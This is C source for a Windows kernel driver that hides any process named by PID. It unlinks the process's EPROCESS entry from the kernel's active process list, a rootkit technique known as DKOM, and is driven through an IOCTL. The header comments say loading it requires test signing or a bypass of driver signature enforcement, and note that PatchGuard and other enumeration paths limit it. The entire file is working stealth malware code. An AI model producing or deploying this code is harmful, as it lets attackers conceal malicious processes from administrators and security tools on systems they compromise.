//
// process_hide.c — WDM kernel driver: hide a process via DKOM unlink of
// EPROCESS.ActiveProcessLinks.
//
// Build: WDK "Empty WDM Driver" project, x64. Load requires test signing
// (bcdedit /set testsigning on) or a DSE bypass.
//
// Caveats:
//  - PatchGuard will eventually bugcheck x64 with CRITICAL_STRUCTURE_CORRUPTION.
//  - The process is only hidden from ActiveProcessLinks walkers (tasklist,
//    NtQuerySystemInformation). It is still enumerable via PspCidTable, the
//    CSRSS handle table, thread list, etc.
//  - UniqueProcessId/ActiveProcessLinks offsets vary per build; discovered
//    dynamically below by scanning EPROCESS for the stored PID.
//

#include <ntddk.h>

#define DEVICE_NAME   L"\\Device\\ProcHide"
#define SYMLINK_NAME  L"\\DosDevices\\ProcHide"

#define IOCTL_HIDE_PROCESS \
    CTL_CODE(FILE_DEVICE_UNKNOWN, 0x800, METHOD_BUFFERED, FILE_ANY_ACCESS)

// Byte offset of ActiveProcessLinks within EPROCESS, found at load time.
static ULONG g_ActiveProcessLinksOffset = 0;

//
// UniqueProcessId (HANDLE) sits immediately before ActiveProcessLinks
// (LIST_ENTRY) in EPROCESS on NT5+ x86/x64. Scan for the stored PID value,
// then confirm the candidate field by checking LIST_ENTRY linkage
// (neighbor's Blink must point back at our entry).
//
static ULONG
FindActiveProcessLinksOffset(_In_ PEPROCESS Process)
{
    const HANDLE  pid = PsGetProcessId(Process);
    const UCHAR*  base = (const UCHAR*)Process;
    const ULONG   scanLimit = 0x800; // PID field is early in EPROCESS

    for (ULONG i = 0; i < scanLimit; i += sizeof(PVOID)) {
        if (*(const HANDLE*)(base + i) != pid)
            continue;

        PLIST_ENTRY candidate = (PLIST_ENTRY)(base + i + sizeof(HANDLE));

        if (!candidate->Flink || !candidate->Blink)
            continue;
        if ((ULONG_PTR)candidate->Flink < (ULONG_PTR)MM_SYSTEM_RANGE_START)
            continue;
        if (candidate->Flink->Blink != candidate)
            continue;

        return i + sizeof(HANDLE); // offset of ActiveProcessLinks
    }
    return 0;
}

//
// Unlink the target process's EPROCESS from ActiveProcessLinks.
//
static NTSTATUS
HideProcessById(_In_ HANDLE ProcessId)
{
    PEPROCESS process = NULL;
    NTSTATUS  status;

    status = PsLookupProcessByProcessId(ProcessId, &process);
    if (!NT_SUCCESS(status))
        return status;

    if (g_ActiveProcessLinksOffset == 0) {
        g_ActiveProcessLinksOffset = FindActiveProcessLinksOffset(process);
    }
    if (g_ActiveProcessLinksOffset == 0) {
        ObDereferenceObject(process);
        return STATUS_UNSUCCESSFUL;
    }

    PLIST_ENTRY entry =
        (PLIST_ENTRY)((PUCHAR)process + g_ActiveProcessLinksOffset);

    // Guard: already unlinked entries are self-linked.
    if (entry->Flink != entry || entry->Blink != entry) {
        KIRQL oldIrql;
        KeRaiseIrql(DISPATCH_LEVEL, &oldIrql);

        entry->Blink->Flink = entry->Flink;
        entry->Flink->Blink = entry->Blink;

        // Self-link so any residual traversal doesn't touch freed neighbors.
        entry->Flink = entry;
        entry->Blink = entry;

        KeLowerIrql(oldIrql);
    }

    ObDereferenceObject(process);
    return STATUS_SUCCESS;
}

static NTSTATUS
DispatchCreateClose(_In_ PDEVICE_OBJECT DeviceObject, _Inout_ PIRP Irp)
{
    UNREFERENCED_PARAMETER(DeviceObject);
    Irp->IoStatus.Status = STATUS_SUCCESS;
    Irp->IoStatus.Information = 0;
    IoCompleteRequest(Irp, IO_NO_INCREMENT);
    return STATUS_SUCCESS;
}

static NTSTATUS
DispatchDeviceControl(_In_ PDEVICE_OBJECT DeviceObject, _Inout_ PIRP Irp)
{
    UNREFERENCED_PARAMETER(DeviceObject);

    PIO_STACK_LOCATION stack = IoGetCurrentIrpStackLocation(Irp);
    NTSTATUS status = STATUS_INVALID_DEVICE_REQUEST;
    ULONG_PTR info = 0;

    if (stack->Parameters.DeviceIoControl.IoControlCode == IOCTL_HIDE_PROCESS) {
        if (stack->Parameters.DeviceIoControl.InputBufferLength >= sizeof(ULONG)) {
            HANDLE pid = (HANDLE)(ULONG_PTR)*(ULONG*)Irp->AssociatedIrp.SystemBuffer;
            status = HideProcessById(pid);
        } else {
            status = STATUS_BUFFER_TOO_SMALL;
        }
    }

    Irp->IoStatus.Status = status;
    Irp->IoStatus.Information = info;
    IoCompleteRequest(Irp, IO_NO_INCREMENT);
    return status;
}

static VOID
DriverUnload(_In_ PDRIVER_OBJECT DriverObject)
{
    UNICODE_STRING symlink;
    RtlInitUnicodeString(&symlink, SYMLINK_NAME);
    IoDeleteSymbolicLink(&symlink);
    if (DriverObject->DeviceObject)
        IoDeleteDevice(DriverObject->DeviceObject);
}

NTSTATUS
DriverEntry(_In_ PDRIVER_OBJECT DriverObject, _In_ PUNICODE_STRING RegistryPath)
{
    UNREFERENCED_PARAMETER(RegistryPath);

    UNICODE_STRING deviceName, symlink;
    PDEVICE_OBJECT device = NULL;
    NTSTATUS status;

    RtlInitUnicodeString(&deviceName, DEVICE_NAME);
    RtlInitUnicodeString(&symlink, SYMLINK_NAME);

    status = IoCreateDevice(DriverObject, 0, &deviceName,
                            FILE_DEVICE_UNKNOWN, 0, FALSE, &device);
    if (!NT_SUCCESS(status))
        return status;

    status = IoCreateSymbolicLink(&symlink, &deviceName);
    if (!NT_SUCCESS(status)) {
        IoDeleteDevice(device);
        return status;
    }

    // Pre-resolve the ActiveProcessLinks offset using the System process (PID 4).
    PEPROCESS systemProcess = NULL;
    if (NT_SUCCESS(PsLookupProcessByProcessId((HANDLE)4, &systemProcess))) {
        g_ActiveProcessLinksOffset = FindActiveProcessLinksOffset(systemProcess);
        ObDereferenceObject(systemProcess);
    }

    DriverObject->MajorFunction[IRP_MJ_CREATE]          = DispatchCreateClose;
    DriverObject->MajorFunction[IRP_MJ_CLOSE]           = DispatchCreateClose;
    DriverObject->MajorFunction[IRP_MJ_DEVICE_CONTROL]  = DispatchDeviceControl;
    DriverObject->DriverUnload                          = DriverUnload;

    return STATUS_SUCCESS;
}
